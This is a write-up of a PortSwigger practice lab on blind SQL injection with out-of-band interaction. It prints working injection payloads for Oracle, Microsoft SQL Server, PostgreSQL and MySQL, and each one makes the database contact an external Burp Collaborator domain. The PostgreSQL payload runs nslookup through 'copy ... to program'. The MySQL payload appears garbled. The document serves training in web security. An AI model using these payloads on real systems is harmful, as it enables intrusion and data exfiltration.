# Write-up: Blind SQL injection with out-of-band interaction   
![Homepage](img/01-homepage.png)  
Lab-link: https://portswigger.net/web-security/sql-injection/blind/lab-out-of-band  
Difficulty: Practitioner   
Status: Solved  

## Lab description  
![Lab description](img/02-lab-description.png) 

## Objectives 
Cause a DNS lookup   

## Backgrounds  
### Burp Collaborator   

### [SQL cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)  
Use **DNS lookup** field to perform a DNS lookup to an external domain  
Use **String concatenation** field to concatenate multiple strings to make a single string  
Use **Comments** field to remove the portion of the original query  

## Steps
### 1. Establish a baseline
First, I chose `Gifts` category   
In Burp Suite, I intercepted this HTTP request and sent it to Burp Repeater  
![Request](img/03-request.png)  
In Burp Collaborator, I chose `Copy to clipboard` to copy the external system. The external system was `929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com`
![External system](img/04-external-system.png)  

### 2. Using payload
I did not know this lab's database management system, so I tried payload for each database management system  
It was respectively:  
Oracle:  
`'||(SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com/"> %remote;]>'),'/l') FROM dual)--`  
Microsoft:  
`' (exec master..xp_dirtree '//929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com/a')--`  
PostgreSQL:   
`'||(copy (SELECT '') to program 'nslookup 929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com')--`  
MySQL:  
`' (LOAD_FILE('\\\\929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com\\a')
SELECT ... INTO OUTFILE '\\\\929l5u3dyiq5j4dfqf3xs90x5obfz6nv.oastify.com\a')-- `  
I respectively added these payload after the value of `trackingId`. I used `Ctrl+U` to decode the query. As the sample image below:  
![Add payload for DNS lookup](img/05-payload.png)  

### 3. Find DNS  
After sending the request with Oracle payload, some **soure IP address** were retrieved.  
![DNS lookup](img/06-dns-lookup.png)  
This lab is vulnerable because these DNS could be used to find sensitive information of users  
I returned the lab, and the lab was solved  
![Lab-solved](img/07-lab-solved.png)

